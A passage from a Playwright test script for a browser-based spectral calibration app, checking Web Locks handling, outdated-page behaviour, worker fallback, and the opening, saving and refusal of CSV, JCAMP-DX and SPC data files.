  // (b) The same in the same task as Lock, with nobody holding the lock.
  const contextB = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tabB = await contextB.newPage();
  await ready(tabB, `${origin}/?lv=4&blind=1`);
  await tabB.evaluate(() => {
    document.getElementById("reveal").click();
    new BroadcastChannel("patworks-online").postMessage({ type: "build", schema: 6 });
  });
  await tabB.waitForTimeout(500);
  await idle(tabB);
  const storedB = ownHows(await storedOf(tabB, "exposures"));
  await contextB.close();
  // (c) A file opened after Lock: its fit is shown, then the page turns outdated while its changes wait for the lock.
  const contextC = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tabC = await contextC.newPage();
  await ready(tabC, `${origin}/?lv=4&blind=1`);
  await tabC.locator("#reveal").click();
  const fileC = await saveFrom(tabC);
  fileC.settings.excluded = [{ id: "C7", reason: "from the file" }];
  const lockC = await lockHolder(contextC);
  await tabC.evaluate(() => (document.getElementById("file-status").textContent = ""));
  await startOpening(tabC, "outdated8.json", fileC);
  await lockC.pending(1);
  await lockC.page.evaluate(() => new BroadcastChannel("patworks-online").postMessage({ type: "build", schema: 6 }));
  await tabC.locator("#outdated").waitFor();
  await lockC.release();
  await tabC.waitForFunction(() => /outdated8\.json/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await tabC.waitForTimeout(300);
  await idle(tabC);
  const recordC = await storedOf(tabC, "exposures");
  await contextC.close();
  // (d) The newer build's record is stored while Lock waits: the entry is kept beside it, the newer record untouched.
  const contextD = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tabD = await contextD.newPage();
  await ready(tabD, `${origin}/?lv=4&blind=1`);
  await exclude2(tabD, "C3", "before the newer build");
  const lockD = await lockHolder(contextD);
  await tabD.evaluate(() => document.getElementById("reveal").click());
  await lockD.pending(1);
  const newer = await lockD.page.evaluate(() => {
    const record = { ...JSON.parse(localStorage.getItem("patworks-online:beer:logs:v4")), schema: 6, written: "by a newer build" };
    localStorage.setItem("patworks-online:beer:logs:v4", JSON.stringify(record));
    return JSON.stringify(record);
  });
  await tabD.locator("#outdated").waitFor();
  await lockD.release();
  await tabD.waitForTimeout(500);
  await idle(tabD);
  const asideD = await tabD.evaluate(() => [JSON.parse(localStorage.getItem("patworks-online:beer:held:v4") ?? "null"), localStorage.getItem("patworks-online:beer:logs:v4")]);
  await contextD.close();
  check(
    "review8 1: entries owed for results already shown (Lock, 'shown by opening') are stored when the page turns outdated before its write (lock held, or the same task); beside a newer build's record, never over it",
    [
      shownA,
      storedA.includes("locked"),
      reloadedA.includes("locked"),
      storedB.includes("locked"),
      ownHows(recordC).includes("shown by opening a saved analysis"),
      (recordC?.curation ?? []).filter((e) => !e.imported).map((e) => `${e.action} ${e.id}`),
      ownHows(asideD[0]).includes("locked"),
      asideD[1] === newer,
      errors8,
    ],
    [true, true, true, true, true, ["excluded C7"], true, true, []],
  );
  await context.close();
}
// 2: without Web Locks, nothing that starts a new generation (summaries, removal of copied entries) is offered.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  await context.addInitScript(() => Object.defineProperty(Navigator.prototype, "locks", { get: () => undefined, configurable: true }));
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  for (const lv of ["5", "6", "7", "8", "9", "3", "2", "1", "10", "8"]) await tab.selectOption("#lv", lv);
  const own8 = await saveFrom(tab);
  const copied8 = { ...own8, blind: { ...own8.blind, exposures: [...own8.blind.exposures, ...Array.from({ length: 50 }, (_, i) => ({ at: new Date(Date.UTC(2026, 0, 1) + i * 1000).toISOString(), how: "seen after locking", model: `copied ${i}`, key: `n${i}` }))] } };
  await openIn(tab, "copied8.json", copied8);
  await fillStorage(tab);
  await exclude2(tab, "C7"); // refused: storage is full
  const warning8 = await tab.textContent("#storage-warning");
  const buttons8 = await tab.locator("#storage-warning button").count();
  const removeShown = await tab.isVisible("#remove-copied");
  await freeStorage(tab);
  check(
    "review8 2: without Web Locks the storage warning offers no summary or removal of copied entries, and says why",
    [/This browser lacks Web Locks; summarising and removing copied entries are unavailable here/.test(warning8), buttons8, removeShown],
    [true, 0, false],
  );
  await context.close();
}
// 3: an outdated page holding entries it could not store still offers Save analysis, and says to use it before reloading.
{
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, hasTouch: true });
  const tab = await context.newPage();
  await ready(tab, `${origin}/?lv=4&blind=1`);
  await tab.locator("#reveal").click();
  await fillStorage(tab);
  await tab.selectOption("#lv", "6"); // shown, but its entry cannot be stored
  const owed = await tab.evaluate(() => globalThis.patworksPage.state().exposures.findLast((e) => !e.imported));
  const other = await context.newPage();
  await other.goto(`${origin}/sw.js`);
  await other.evaluate(() => new BroadcastChannel("patworks-online").postMessage({ type: "build", schema: 6 }));
  await tab.locator("#outdated").waitFor();
  await idle(tab);
  const usable = await tab.evaluate(() => !document.getElementById("analysis-save").closest("[inert]"));
  const bar = await tab.textContent("#outdated");
  const barSays = await tab.isVisible("#outdated-save");
  let kept = false;
  if (usable) {
    const file8 = await saveFrom(tab);
    kept = file8.blind.exposures.some((e) => e.key === owed?.key && e.at === owed?.at);
  }
  await freeStorage(tab);
  check(
    "review8 3: an outdated page with entries only on the page keeps Save analysis, its bar says to save them, then reload, and the saved file holds them",
    [usable, barSays && /Save analysis to keep the entries of models shown on this page, then reload/.test(bar), kept],
    [true, true, true],
  );
  await context.close();
}

// Locking while a newer fit is pending would log the model just left: it is
// refused, with the reason, and nothing is logged or shown. Once the new model
// is on screen, Lock logs that one alone.
const raceContext = await browser.newContext();
const race = await raceContext.newPage();
race.on("pageerror", (error) => errors.push(`race: ${error.message}`));
await race.goto(`${origin}/?blind=1&lv=4`);
await race.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
await race.waitForFunction(() => globalThis.patworksPage.engine().worker, null, { timeout: 20000 });
await race.evaluate(() => {
  const scatter = document.getElementById("pre-scatter");
  scatter.value = "none";
  scatter.dispatchEvent(new Event("change")); // a new fit starts in the worker
  document.getElementById("reveal").click(); // pressed before it returns
});
const raceSaid = await race.textContent("#file-status");
await idle(race);
const raceRefused = [raceSaid, await race.$$eval("#blind-status li", (items) => items.length), await race.textContent("#tile-rmsep")];
await race.evaluate(() => document.getElementById("reveal").click());
await idle(race);
const raceLog = await race.$$eval("#blind-status li", (items) => items.map((item) => item.textContent));
check(
  "blind: a lock during a pending fit is refused with the reason, with nothing logged or shown; pressed again, it logs the new model alone",
  [...raceRefused, raceLog.length, /^no preprocessing, 400–2250 nm, 4 LV.*: locked/.test(raceLog[0] ?? ""), (await race.textContent("#tile-rmsep")) !== "hidden"],
  ["Not locked: the model for the last change is still being fitted. Lock once it is on screen.", 0, "hidden", 1, true, true],
);
await raceContext.close();

// Without a worker (blocked here), the page computes the same numbers itself.
const noWorker = await browser.newPage();
noWorker.on("pageerror", (error) => errors.push(`no worker: ${error.message}`));
await noWorker.route("**/engine-worker.js", (route) => route.fulfill({ status: 404, body: "" }));
await noWorker.goto(`${origin}/?lv=4`);
await noWorker.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–", null, { timeout: 30000 });
check(
  "without a worker the page computes on its own thread, with the same result",
  [/on the page/.test(await noWorker.textContent("#engine")), await noWorker.textContent("#tile-rmsep")],
  [true, "0.792"],
);
await noWorker.close();

// Your own spectra in the page: beer opened as a CSV gives the same numbers;
// a file with a descending axis and no test set runs on cross-validation;
// a saved analysis of one study is refused in another; back to beer.
const ownContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const own = await ownContext.newPage();
own.on("console", (message) => message.type() === "error" && errors.push(`own: ${message.text()}`));
own.on("pageerror", (error) => errors.push(`own: ${error.message}`));
await own.goto(origin);
await own.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
const [beerCsv] = await Promise.all([own.waitForEvent("download"), own.locator("#script-example").tap()]);
const openSpectra = async (name, content) => {
  await own.setInputFiles("#spectra-open", { name, mimeType: "text/csv", buffer: Buffer.from(content) });
  await own.waitForFunction((n) => document.getElementById("file-status").textContent.includes(n), name, { timeout: 30000 });
  await idle(own);
  return own.textContent("#file-status");
};
const beerText = await readFile(await beerCsv.path(), "utf8");
check("own: beer.csv opens in the page", /^Opened beer\.csv: 60 spectra of 926 points, 40 calibration, 20 test/.test(await openSpectra("beer.csv", beerText)), true);
await own.selectOption("#lv", "4");
check(
  "own: the page computes Appendix A2 from the CSV, with its labels",
  [await own.textContent("#tile-rmsecv"), await own.textContent("#tile-rmsep"), await own.textContent("#tile-rmsep-note"), /^beer\.csv: 60 spectra/.test(await own.textContent("#lede"))],
  ["1.186", "0.792", "% Plato, 20 test samples", true],
);
await own.locator("#code-panel summary").tap();
await own.locator("#code-run").tap();
await own.waitForFunction(() => /results/.test(document.getElementById("code-status").textContent));
check("own: Run it here agrees with the plots", /^Same results/.test(await own.textContent("#code-status")), true);
await own.locator("#script-insert").tap();
await own.locator("#script-run").tap();
await own.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent));
check("own: the generated script runs on the opened file (attached automatically)", /^Done/.test(await own.textContent("#script-status")), true);
const [ownSaved] = await Promise.all([own.waitForEvent("download"), own.locator("#analysis-save").tap()]);
// Calibration beers only, axis reversed (descending, like wavenumbers), no role column.
const beerRows = beerText.trim().split("\n").map((line) => line.split(","));
const header = beerRows[0];
const reversed = [
  ["id", header[2], ...header.slice(3).reverse()].join(","),
  ...beerRows.slice(1).filter((cells) => cells[1] === "calibration").map((cells) => [cells[0], cells[2], ...cells.slice(3).reverse()].join(",")),
].join("\n");
check("own: a descending, calibration-only file opens", /40 calibration \(no test set: cross-validation only\)/.test(await openSpectra("calibration-reversed.csv", reversed)), true);
await own.selectOption("#lv", "4");
check(
  "own: …computes cross-validation on the reversed axis, and the test-set parts step aside",
  [
    await own.textContent("#tile-rmsecv"),
    await own.textContent("#tile-rmsep"),
    await own.evaluate(() => [document.getElementById("share-card").hidden, document.getElementById("test-set-controls").hidden, document.querySelectorAll(".beer-only:not([hidden])").length]),
  ],
  ["1.186", "–", [true, true, 0]],
);
await own.setInputFiles("#analysis-open", await ownSaved.path());
await own.waitForFunction(() => /was made from/.test(document.getElementById("file-status").textContent));
check("own: an analysis of another study is refused, naming it", /was made from beer\.csv; open that/.test(await own.textContent("#file-status")), true);
check("own: a file that is not spectra is refused with the reason", /was not opened\. NO_AXIS/.test(await openSpectra("notes.csv", "a,b\n1,2\n")), true);
// The same calibration beers with their own wavelengths, descending: a narrow
// window must give what beer gives for 1100-1328 nm on calibration beers.
const descending = [
  ["id", header[2], ...header.slice(3).reverse()].join(","),
  ...beerRows.slice(1).filter((cells) => cells[1] === "calibration").map((cells) => [cells[0], cells[2], ...cells.slice(3).reverse()].join(",")),
].join("\n");
await openSpectra("calibration-descending.csv", descending);
await own.fill("#window-from", "1328");
await own.locator("#window-from").dispatchEvent("change");
await own.fill("#window-to", "1100");
await own.locator("#window-to").dispatchEvent("change");
await idle(own);
check("own: a window on a descending axis is the same window", [await own.inputValue("#window-from"), await own.inputValue("#window-to"), await own.textContent("#tile-rmsecv"), await own.textContent("#tile-lv")], ["1328", "1100", "0.158", "9"]);
// Folds carried over from beer are clamped to a small file's rows.
await own.locator("#study-beer").tap();
await idle(own);
await own.fill("#cv-folds", "20");
await own.locator("#cv-folds").dispatchEvent("change");
await idle(own);
const small = [beerRows[0].join(","), ...beerRows.slice(1, 7), ...beerRows.slice(41, 43)].map((cells) => (Array.isArray(cells) ? cells.join(",") : cells)).join("\n");
await own.locator("#cv-folds").blur();
check("own: a 6-row file opens with the folds clamped", [/^Opened small\.csv: 8 spectra/.test(await openSpectra("small.csv", small)), await own.inputValue("#cv-folds"), (await own.textContent("#tile-rmsecv")) !== "–"], [true, "6", true]);
await own.locator("#study-beer").tap();
await idle(own);
check(
  "own: back to beer",
  [(await own.textContent("#tile-rmsep")) !== "–", await own.textContent("#tile-rmsep-note"), await own.evaluate(() => document.querySelectorAll(".beer-only:not([hidden])").length)],
  [true, "% Plato, 20 test beers", 2],
);
await ownContext.close();

// Instrument files in the page: JCAMP-DX and SPC spectra opened with a
// reference table (synthetic sets from tools/page_fixtures.mjs). The page's
// numbers must equal those of its generated script run in the script cell;
// saved analyses round-trip; the study is keyed by its files, whatever order
// they are picked in; each refusal says why.
const { pageFixtures } = await import(join(root, "tools/page_fixtures.mjs"));
const fixtures = pageFixtures();
const instrumentContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const inst = await instrumentContext.newPage();
inst.on("console", (message) => message.type() === "error" && errors.push(`instrument: ${message.text()}`));
inst.on("pageerror", (error) => errors.push(`instrument: ${error.message}`));
inst.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
await inst.goto(origin);
await inst.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
const asInputs = (files) => files.map(({ name, buffer }) => ({ name, mimeType: "application/octet-stream", buffer }));
const openAnalysisIn = async (path) => {
  await inst.evaluate(() => (document.getElementById("file-status").textContent = ""));
  await inst.setInputFiles("#analysis-open", path);
  await inst.waitForFunction(() => document.getElementById("file-status").textContent !== "", null, { timeout: 30000 });
  await idle(inst);
  return inst.textContent("#file-status");
};
/** `asked`: the page asks what the columns of the table are (this is what it says); no answer is given. */
const openSet = async (files, asked = null) => {
  await inst.evaluate(() => (document.getElementById("file-status").textContent = ""));
  await inst.setInputFiles("#spectra-open", asInputs(files));
  if (asked) {
    await inst.waitForSelector("#columns-dialog[open]", { timeout: 30000 });
    const question = await inst.textContent("#columns-dialog");
    check("instrument: asked what the columns are", asked.test(question) ? true : question, true);
    await inst.click("#columns-cancel");
  }
  await inst.waitForFunction(() => /^(Opened|.* not opened)/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
  await idle(inst);
  return inst.textContent("#file-status");
};
/** Run the script cell's generated code, plus a line that prints every prediction; compare with the page. */
const scriptAgrees = async (what) => {
  const page = await inst.evaluate(() => globalThis.patworksPage.numbers());
  await inst.locator("#script-insert").tap();
  const generated = await inst.inputValue("#script");
  const test = page.testPredictions.length > 0;
  await inst.fill(
    "#script",
    generated + `\nprint(JSON.stringify({ oof: Array.from(cv.predictions.values), test: ${test ? "evaluation.rows.map((row) => row.predicted)" : "[]"} }));`,
  );
  await inst.locator("#script-run").tap();
  await inst.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 30000 });
  const status = await inst.textContent("#script-status");
  const outputs = await inst.locator("#script-output pre").allTextContents();
  if (!/^Done/.test(status)) return check(`${what}: the generated script runs`, [status, outputs.slice(-1)], ["Done", []]);
  // With batches, the errors by batch are printed before the summary.
  const batches = Boolean(page.units);
  const summary = JSON.parse(outputs[batches ? 1 : 0]);
  const predictions = JSON.parse(outputs[outputs.length - 1]);
  if (batches) {
    const byBatch = JSON.parse(outputs[0]);
    const gaps = [["batch", "equalGroup"], ["row", "pooled"], ["mean", "meanGroup"]].flatMap(([unit, field]) => [byBatch.rmsecv[field] - page.units[unit].rmsecv, ...(test ? [byBatch.rmsep[field] - page.units[unit].rmsep] : [])]);
    check(`${what}: ... and its errors by batch`, gaps.every((gap) => Math.abs(gap) <= 1e-12) ? true : gaps, true);
  }
  let worst = Math.abs(summary.rmsecv - page.rmsecv);
  if (test) worst = Math.max(worst, Math.abs(summary.rmsep - page.rmsep));
  predictions.oof.forEach((v, i) => (worst = Math.max(worst, Math.abs(v - page.outOfFold[i]))));
  predictions.test.forEach((v, i) => (worst = Math.max(worst, Math.abs(v - page.testPredictions[i]))));
  const shapes = [predictions.oof.length, predictions.test.length];
  check(
    `${what}: the generated script reproduces the page (RMSECV ${page.rmsecv.toFixed(10)}${test ? `, RMSEP ${page.rmsep.toFixed(10)}` : ""}, largest difference ${worst.toExponential(1)})`,
    [shapes, worst <= 1e-12, generated.includes("pw.datasets.withReferences(spectra, files[")],
    [[page.outOfFold.length, page.testPredictions.length], true, true],
  );
  return page;
};

const jcampStatus = await openSet(fixtures.jcamp);
check(
  "instrument: a JCAMP-DX set with its table opens, saying what was matched and ignored",
  jcampStatus,
  "Opened 12 JCAMP-DX files and refs.csv: 12 spectra of 101 points (1100–1300 nm), 9 calibration, 3 test. 2 matched their rows by file name. " +
    "1 row of refs.csv had no spectrum and was ignored (Sample 99). They stay on this device.",
);
check(
  "instrument: …the page takes the axis, the response and its unit from the files",
  [await inst.textContent("#lede"), await inst.textContent("#window-legend"), await inst.textContent("#tile-rmsep-note")],
  ["12 JCAMP-DX files and refs.csv: 12 spectra of 101 points, 9 calibration and 3 test; Moisture in %. Computed in your browser; nothing is uploaded.", "Window (nm)", "%, 3 test samples"],
);
const jcampKey = (await inst.evaluate(() => globalThis.patworksPage.numbers())).key;
check("instrument: the study is keyed by a digest of its files", /^spectra-[0-9a-f]{16}$/.test(jcampKey), true);
check(
  "instrument: every file is attached to the script cell (13 files)",
  (await inst.textContent("#script-files")).match(/\.(jdx|csv) \(/g)?.length,
  13,
);
await scriptAgrees("instrument: JCAMP-DX");
await inst.locator("#code-panel summary").tap();
await inst.locator("#code-run").tap();
await inst.waitForFunction(() => /results/.test(document.getElementById("code-status").textContent));
check("instrument: Run it here agrees with the plots", /^Same results/.test(await inst.textContent("#code-status")), true);
// Save, then open the analysis again: every prediction matches.
await inst.selectOption("#lv", "3");
await inst.fill("#script", 'print("kept for these files")');
const [instSaved] = await Promise.all([inst.waitForEvent("download"), inst.locator("#analysis-save").tap()]);
const instSavedJson = JSON.parse(await readFile(await instSaved.path(), "utf8"));
check(
  "instrument: a saved analysis names the files and their digest",
  [instSavedJson.study.name, instSavedJson.study.files.length, instSavedJson.study.files[0], /^[0-9a-f]{64}$/.test(instSavedJson.study.sha256), instSavedJson.settings.numComponents],
  ["12 JCAMP-DX files and refs.csv", 13, "refs.csv", true, 3],
);
await openAnalysisIn(await instSaved.path());
check("instrument: …and opens again with every prediction matching", /: all 12 saved predictions match/.test(await inst.textContent("#file-status")), true);
// After a reload the page shows beer (as for a CSV file); the same files,
// picked in another order, are the same study: same key, its script kept,
// and the saved analysis opens.
await inst.reload();
await inst.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
check("instrument: after a reload the page shows beer again", await inst.textContent("#tile-rmsep-note"), "% Plato, 20 test beers");
await openSet([...fixtures.jcamp].reverse());
check(
  "instrument: the same files in another order are the same study, with its script",
  [(await inst.evaluate(() => globalThis.patworksPage.numbers())).key, await inst.inputValue("#script")],
  [jcampKey, 'print("kept for these files")'],
);
await openAnalysisIn(await instSaved.path());
check("instrument: …and the saved analysis opens there, every prediction matching", /: all 12 saved predictions match/.test(await inst.textContent("#file-status")), true);
const changed = fixtures.jcamp.map((f) => (f.name === "refs.csv" ? { name: f.name, buffer: Buffer.from(f.buffer.toString().replace("Sample 99", "Sample 98")) } : f));
await openSet(changed);
check("instrument: a changed reference table is another study", (await inst.evaluate(() => globalThis.patworksPage.numbers())).key !== jcampKey, true);
await openAnalysisIn(await instSaved.path());
check(
  "instrument: …where the saved analysis is refused",
  / was made from a different revision of the 12 JCAMP-DX files and refs\.csv data; not opened\.$/.test(await inst.textContent("#file-status")),
  true,
);

// SPC multifiles with a semicolon table (decimal commas, a batch column).
check(
  "instrument: two SPC multifiles with a table open, with their batches",
  await openSet(fixtures.spc),
  "Opened 2 SPC files and fat.csv: 13 spectra of 101 points (1100–1300 nm), 11 calibration, 2 test, 2 groups (batch). The cross-validation keeps batches whole: one batch at a time. They stay on this device.",
);
await scriptAgrees("instrument: SPC");
const [spcSaved] = await Promise.all([inst.waitForEvent("download"), inst.locator("#analysis-save").tap()]);
await openAnalysisIn(await spcSaved.path());
check("instrument: an SPC analysis round-trips", /: all 13 saved predictions match/.test(await inst.textContent("#file-status")), true);

// JCAMP-DX and SPC together, on one axis; a tab-delimited .txt table.
check(
  "instrument: JCAMP-DX and SPC files on one axis open together",
  await openSet(fixtures.mixed),
  "Opened 6 JCAMP-DX files, 2 SPC files and protein.txt: 11 spectra of 101 points (1100–1300 nm), 9 calibration, 2 test. 3 matched their rows by file name. They stay on this device.",
);
await scriptAgrees("instrument: mixed");
check("instrument: the mixed script stacks both readers", /pw\.datasets\.stack\(\[\n  pw\.datasets\.fromJCAMP\([\s\S]*\n  pw\.datasets\.fromSPC\(/.test(await inst.inputValue("#script")), true);
const [mixedSaved] = await Promise.all([inst.waitForEvent("download"), inst.locator("#analysis-save").tap()]);
await openAnalysisIn(await mixedSaved.path());
check("instrument: a mixed analysis round-trips", /: all 11 saved predictions match/.test(await inst.textContent("#file-status")), true);

// Refusals: the study on screen stays.
const keyBefore = await inst.evaluate(() => globalThis.patworksPage.numbers().key);
const jcampOnly = fixtures.jcamp.filter((f) => f.name.endsWith(".jdx"));
const refusals = [
  [
    "no reference table: the table's format, and the script cell",
    jcampOnly,
    /^12 JCAMP-DX files were not opened: the page needs reference values: open the spectra together with one reference table \(\.csv, \.tsv or \.txt\) whose header names an id column \(id, sample, name, file or spectrum; each row's id is a spectrum's title or file name\), one column of reference values headed by their name, such as "moisture \(%\)", and optionally role \(calibration or test\) and group \(group, batch, run or lot\) columns\. Spectra alone can be explored in the script cell: Attach files…, then pw\.datasets\.fromJCAMP, fromSPC, fromOPUS or fromMRSpectra\.$/,
  ],
  [
    "spectra without a row: up to five named",
    [...jcampOnly, { name: "few.csv", buffer: Buffer.from("id,y\nSample 01,1.5\nSample 02,2.5\nSample 03,3.5\nSample 04,4.5\nSample 05,5.5\n") }],
    /^12 JCAMP-DX files and few\.csv were not opened: 7 spectra have no row in few\.csv \(Sample 06, Sample 07, Sample 08, Sample 09, Sample 10, …\)\. A row's id must be the spectrum's id: its title, or its file name \(with #k for the k-th spectrum of a file\); a file with one spectrum may also be named without its extension\.$/,
  ],
  ["two tables", [...jcampOnly, ...fixtures.spc.filter((f) => f.name.endsWith(".csv")), fixtures.jcamp.find((f) => f.name === "refs.csv")], /^12 JCAMP-DX files, fat\.csv and refs\.csv were not opened: there are 2 tables; open the spectra with exactly one reference table\.$/],
  ["a file of another kind", [...fixtures.jcamp, { name: "notes.pdf", buffer: Buffer.from("%PDF-1.4") }], /^12 JCAMP-DX files, refs\.csv and notes\.pdf were not opened: notes\.pdf is not JCAMP-DX \(\.jdx, \.dx, \.jcamp\), SPC \(\.spc\), OPUS \(\.0, \.1, … or \.opus\), MRSpectra \(\.mrspectra, with its \.json sidecar\) or a reference table \(\.csv, \.tsv, \.txt\)\.$/],
  [
    "JCAMP-DX and SPC on two axes: the reader's message",
    fixtures.mixedAxes,
    /^6 JCAMP-DX files, d\.spc and protein\.txt were not opened: the JCAMP-DX and SPC spectra are not on one axis, and spectra are never resampled\. The spectra of d\.spc have a different axis \(102 points, 1100 to 1302 nm\) from those of 6 JCAMP-DX files \(101 points, 1100 to 1300 nm\)\. Spectra are not resampled: open files measured on one axis together, and the others on their own\.$/,
  ],
  [
    "two JCAMP-DX files on two axes",
    [fixtures.jcamp[0], { name: "x.jdx", buffer: Buffer.from(fixtures.shortSpectra[0].buffer) }, { name: "t.csv", buffer: Buffer.from("id,y\nSample 01,1\nP1,2\n") }],
    /^2 JCAMP-DX files and t\.csv were not opened: AXIS_MISMATCH: x\.jdx has a different axis \(8 points, 1100 to 1114 nm\) from s01\.jdx \(101 points, 1100 to 1300 nm\)\. Spectra are not resampled/,
  ],
  ["too few calibration rows", [...jcampOnly, { name: "roles.csv", buffer: Buffer.from(["id,role,y", ...jcampOnly.map((_, i) => `Sample ${String(i + 1).padStart(2, "0")},${i < 5 ? "calibration" : "test"},${i + 0.5}`)].join("\n")) }], /were not opened: there are 5 calibration rows; cross-validation needs at least 6\.$/],
  ["too few points", fixtures.shortSpectra, /^8 JCAMP-DX files and short\.csv were not opened: the spectra have 8 points; the page needs at least 10\.$/],
  ["a missing reference value", [...jcampOnly, { name: "gap.csv", buffer: Buffer.from(["id,y", ...jcampOnly.map((_, i) => `Sample ${String(i + 1).padStart(2, "0")},${i === 2 ? "NA" : i}`)].join("\n")) }], /were not opened: 1 row has no reference value \(Sample 03\)\. The page cannot use it yet\.$/],
  ["a file over 32 MB, before it is read", [{ name: "big.spc", buffer: Buffer.alloc(33e6) }, fixtures.spc[2]], /^big\.spc and fat\.csv were not opened: big\.spc is 33\.0 MB; files may be up to 32 MB\.$/],
  ["two files of one name", [fixtures.jcamp[0], fixtures.jcamp[0], fixtures.jcamp[12]], /were not opened: two of the files are called s01\.jdx\.$/],
  ["only tables", [fixtures.jcamp[12], fixtures.spc[2]], /^fat\.csv and refs\.csv were not opened: open one CSV file of spectra at a time, or instrument files \(JCAMP-DX, SPC, OPUS or MRSpectra\) together with one reference table\.$/],
];
for (const [what, files, pattern] of refusals) {
  const message = await openSet(files);
  check(`instrument: refused, ${what}`, pattern.test(message) ? true : message, true);
}
// Review findings: page wording for table problems, a repeated title, a
// spectra CSV picked as the table, a counting column.
const retitled = (titles) =>
  fixtures.jcamp.map((f) => (titles[f.name] ? { name: f.name, buffer: Buffer.from(f.buffer.toString("utf8").replace(/^##TITLE=.*$/m, `##TITLE=${titles[f.name]}`)) } : f));
const refusals2 = [
  [
    "a repeated title: the ids fell back to file names, and the message says why",
    retitled({ "s05.jdx": "Sample 04" }),
    /were not opened: 10 spectra have no row in refs\.csv \(s01\.jdx, s02\.jdx, s03\.jdx, s04\.jdx, s05\.jdx, …\)\. The ids are file names, not titles, because a title repeats: "Sample 04" \(s04\.jdx, s05\.jdx\); titles become ids only when every spectrum read together has a different one\./,
  ],
  ["a reference column that counts the rows", [...jcampOnly, { name: "count.csv", buffer: Buffer.from(["Sample,Nr", ...jcampOnly.map((_, i) => `Sample ${String(i + 1).padStart(2, "0")},${i + 1}`)].join("\n")) }], /were not opened: AMBIGUOUS_RESPONSE: count\.csv: The column "Nr" counts the rows \(1, 2, 3, \.\.\.\): is it a sample number\?/],
  ["two group columns, neither chosen", [...jcampOnly, { name: "grp.csv", buffer: Buffer.from("Sample,Batch,Run,Moisture (%)\nSample 01,1,2,3\n") }], /^12 JCAMP-DX files and grp\.csv were not opened: no columns were chosen\. Nothing changed\.$/, /say what each column of grp\.csv holds\./],
  ["two response columns, neither chosen", [...jcampOnly, { name: "wide.csv", buffer: Buffer.from("id,a,b\nSample 01,1,2\n") }], /^12 JCAMP-DX files and wide\.csv were not opened: no columns were chosen\. Nothing changed\.$/, /say what each column of wide\.csv holds\..*Choose which column holds the reference values\./],
  ["a spectra CSV picked as the table, briefly", [fixtures.jcamp[0], { name: "beer.csv", buffer: Buffer.from(beerText) }], /^s01\.jdx and beer\.csv were not opened: beer\.csv holds spectra \(926 columns headed by numbers\), not reference values\. Open a spectra CSV file on its own; with instrument files, pick a reference table: an id column and one column of reference values\.$/],
];
for (const [what, files, pattern, asked] of refusals2) {
  const message = await openSet(files, asked);
  check(`instrument: refused, ${what}`, pattern.test(message) ? true : message, true);
}
check("instrument: after the refusals the study on screen is unchanged", await inst.evaluate(() => globalThis.patworksPage.numbers().key), keyBefore);
// NFC and NFD spellings of one title, the table keyed by file name: opens.
const nfcSet = retitled({ "s01.jdx": "Caf\u00e9", "s02.jdx": "Cafe\u0301" }).map((f) =>
  f.name === "refs.csv" ? { name: f.name, buffer: Buffer.from(f.buffer.toString().replace("Sample 01,", "s01,").replace("Sample 02,", "s02,")) } : f,
);
check("instrument: ids equal after NFC open when the table keys them by file name", /^Opened 12 JCAMP-DX files and refs\.csv: 12 spectra .* 4 matched their rows by file name\./.test(await openSet(nfcSet)) ? true : await inst.textContent("#file-status"), true);
// Forty files with one title: the note names a few files, not all.
const { jcampFile, synthetic } = await import(join(root, "tools/page_fixtures.mjs"));
const oneTitle = synthetic({ count: 40, axis: Array.from({ length: 101 }, (_, k) => 1100 + 2 * k), seed: 61 });
const oneTitleSet = [
  ...oneTitle.rows.map((values, i) => ({ name: `n${String(i).padStart(2, "0")}.jdx`, buffer: jcampFile({ title: "NIR spectrum", first: 1100, last: 1300, values }) })),
  { name: "titles.csv", buffer: Buffer.from(["id,y", ...oneTitle.y.map((v, i) => `NIR spectrum ${i},${v}`)].join("\n")) },
];
const oneTitleStatus = await openSet(oneTitleSet);
check(
  "instrument: the repeated-title note is short with many files",
  [/The ids are file names, not titles, because a title repeats: "NIR spectrum" \(n00\.jdx, n01\.jdx, n02\.jdx and 37 more\);/.test(oneTitleStatus), oneTitleStatus.length < 700],
  [true, true],
);
// A UTF-8 title survives a stray control byte in its file (decoded as the
// script cell decodes it, by UTF-8 validity, not by control bytes).
const stray = retitled({ "s01.jdx": "Probe Müller" }).map((f) =>
  f.name === "s01.jdx" ? { name: f.name, buffer: Buffer.concat([Buffer.from("$$ \x1f\r\n"), f.buffer]) } : f.name === "refs.csv" ? { name: f.name, buffer: Buffer.from(f.buffer.toString().replace("Sample 01,", "Probe Müller,")) } : f,
);
check("instrument: a UTF-8 title with a stray control byte in its file still matches", /^Opened 12 JCAMP-DX files and refs\.csv: 12 spectra/.test(await openSet(stray)), true);
check("instrument: …and its id is the title as written", (await inst.evaluate(() => globalThis.patworksPage.numbers().ids ?? []))[0] ?? null, "Probe Müller");
// Files that are not UTF-8: one note for all of them.
const latin = retitled(Object.fromEntries(jcampOnly.map((f, i) => [f.name, `Café ${String(i + 1).padStart(2, "0")}`]))).map((f) =>
  f.name.endsWith(".jdx") ? { name: f.name, buffer: Buffer.from(f.buffer.toString("utf8"), "latin1") } : { name: f.name, buffer: Buffer.from(f.buffer.toString().replace(/^Sample (\d\d),/gm, "Café $1,").replace(/^s(\d\d),/gm, "Café $1,")) },
);
const latinStatus = await openSet(latin);
check(
  "instrument: files read as Windows-1252 get one note",
